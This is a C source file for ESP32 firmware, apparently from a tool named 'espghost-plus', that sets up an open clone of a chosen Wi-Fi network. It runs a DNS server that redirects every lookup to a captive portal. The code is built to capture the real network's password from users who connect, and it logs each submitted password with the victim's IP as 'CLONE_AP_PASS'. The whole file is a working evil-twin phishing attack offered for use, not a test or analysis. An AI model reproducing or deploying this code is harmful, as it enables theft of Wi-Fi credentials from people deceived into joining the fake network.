#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include <errno.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>
#include "clone_ap.h"
#include "app_log.h"
#include "esp_wifi.h"
#include "esp_netif.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "lwip/sockets.h"

static clone_ap_status_t s = {0};
static TaskHandle_t s_dns_task = NULL;
static volatile bool s_dns_run = false;
static int s_dns_sock = -1;

static void dns_task(void *arg)
{
    (void)arg;
    uint8_t buf[512];
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(53);
    addr.sin_addr.s_addr = htonl(INADDR_ANY);

    s_dns_sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (s_dns_sock < 0) { app_log("clone_ap: dns socket failed errno=%d", errno); s_dns_task=NULL; vTaskDelete(NULL); return; }
    int yes = 1;
    setsockopt(s_dns_sock, SOL_SOCKET, SO_REUSEADDR, &yes, sizeof(yes));
    struct timeval tv = {.tv_sec = 1, .tv_usec = 0};
    setsockopt(s_dns_sock, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    if (bind(s_dns_sock, (struct sockaddr*)&addr, sizeof(addr)) < 0) {
        app_log("clone_ap: dns bind failed errno=%d", errno);
        close(s_dns_sock); s_dns_sock=-1; s_dns_task=NULL; vTaskDelete(NULL); return;
    }
    app_log("clone_ap: DNS captive portal active");

    while (s_dns_run) {
        struct sockaddr_in src = {0}; socklen_t sl = sizeof(src);
        int n = recvfrom(s_dns_sock, buf, sizeof(buf), 0, (struct sockaddr*)&src, &sl);
        if (n < 12) continue;
        /* build minimal DNS response pointing all A queries to 192.168.4.1 */
        uint8_t resp[512];
        memcpy(resp, buf, n);
        resp[2] = 0x81; resp[3] = 0x80; /* standard response, no error */
        /* qdcount kept, ancount = 1 */
        resp[6] = 0x00; resp[7] = 0x01;
        resp[8] = 0x00; resp[9] = 0x00; /* nscount */
        resp[10]= 0x00; resp[11]=0x00; /* arcount */
        int p = n;
        /* answer */
        resp[p++] = 0xC0; resp[p++] = 0x0C; /* name pointer to question */
        resp[p++] = 0x00; resp[p++] = 0x01; /* type A */
        resp[p++] = 0x00; resp[p++] = 0x01; /* class IN */
        resp[p++] = 0x00; resp[p++] = 0x00; resp[p++] = 0x00; resp[p++] = 0x3C; /* ttl 60 */
        resp[p++] = 0x00; resp[p++] = 0x04; /* rdlength */
        resp[p++] = 192; resp[p++] = 168; resp[p++] = 4; resp[p++] = 1;
        sendto(s_dns_sock, resp, p, 0, (struct sockaddr*)&src, sl);
    }

    if (s_dns_sock >= 0) { close(s_dns_sock); s_dns_sock = -1; }
    s_dns_task = NULL;
    vTaskDelete(NULL);
}

static void dns_start(void)
{
    if (s_dns_task) return;
    s_dns_run = true;
    xTaskCreate(dns_task, "dns_cap", 4096, NULL, 4, &s_dns_task);
}

static void dns_stop(void)
{
    s_dns_run = false;
    if (s_dns_sock >= 0) { shutdown(s_dns_sock, SHUT_RDWR); }
    /* task exits on its own */
}

esp_err_t clone_ap_start(const char *ssid, uint8_t channel)
{
    if (!ssid || !ssid[0]) return ESP_ERR_INVALID_ARG;
    if (channel < 1 || channel > 13) channel = 1;

    wifi_config_t apcfg = {0};
    strncpy((char*)apcfg.ap.ssid, ssid, sizeof(apcfg.ap.ssid)-1);
    apcfg.ap.ssid_len = strlen((const char*)apcfg.ap.ssid);
    apcfg.ap.channel = channel;
    apcfg.ap.max_connection = 4;
    apcfg.ap.authmode = WIFI_AUTH_OPEN; /* open so clients connect; portal captures password */
    apcfg.ap.beacon_interval = 100;

    esp_err_t err = esp_wifi_set_config(WIFI_IF_AP, &apcfg);
    if (err != ESP_OK) {
        app_log("clone_ap: set_config failed: %s", esp_err_to_name(err));
        return err;
    }
    // keep APSTA mode; channel follows AP config
    err = esp_wifi_set_mode(WIFI_MODE_APSTA);
    if (err != ESP_OK) {
        app_log("clone_ap: set_mode failed: %s", esp_err_to_name(err));
    }

    memset(&s, 0, sizeof(s));
    s.running = true;
    strncpy(s.ssid, ssid, sizeof(s.ssid)-1);
    s.channel = channel;
    strncpy(s.last_pass, "(none)", sizeof(s.last_pass)-1);
    strncpy(s.last_ip, "-", sizeof(s.last_ip)-1);

    dns_start();
    app_log("clone_ap: started ssid='%s' ch=%u (open + captive portal)", s.ssid, (unsigned)s.channel);
    app_log("clone_ap: connect to '%s' and open any http page to see portal; submissions logged as CLONE_AP_PASS", s.ssid);
    return ESP_OK;
}

esp_err_t clone_ap_stop(void)
{
    dns_stop();

    wifi_config_t apcfg = {0};
    strcpy((char*)apcfg.ap.ssid, "espghost-plus");
    apcfg.ap.ssid_len = strlen("espghost-plus");
    apcfg.ap.channel = 1;
    apcfg.ap.max_connection = 2;
    apcfg.ap.authmode = WIFI_AUTH_OPEN;
    esp_err_t err = esp_wifi_set_config(WIFI_IF_AP, &apcfg);
    if (err != ESP_OK) {
        app_log("clone_ap: restore config failed: %s", esp_err_to_name(err));
    }
    s.running = false;
    app_log("clone_ap: stopped, restored AP ssid=espghost-plus ch=1");
    return err;
}

void clone_ap_get_status(clone_ap_status_t *out)
{
    if (!out) return;
    *out = s;
}

void clone_ap_record_submit(const char *ip, const char *pass)
{
    if (!ip) ip = "-";
    if (!pass) pass = "";
    strncpy(s.last_ip, ip, sizeof(s.last_ip)-1); s.last_ip[sizeof(s.last_ip)-1]=0;
    strncpy(s.last_pass, pass, sizeof(s.last_pass)-1); s.last_pass[sizeof(s.last_pass)-1]=0;
    s.submits++;
    app_log("CLONE_AP_PASS: ssid='%s' ip=%s password='%s'", s.ssid[0]?s.ssid:"-", s.last_ip, s.last_pass);
}

bool clone_ap_is_running(void){ return s.running; }
const char *clone_ap_ssid(void){ return s.ssid; }
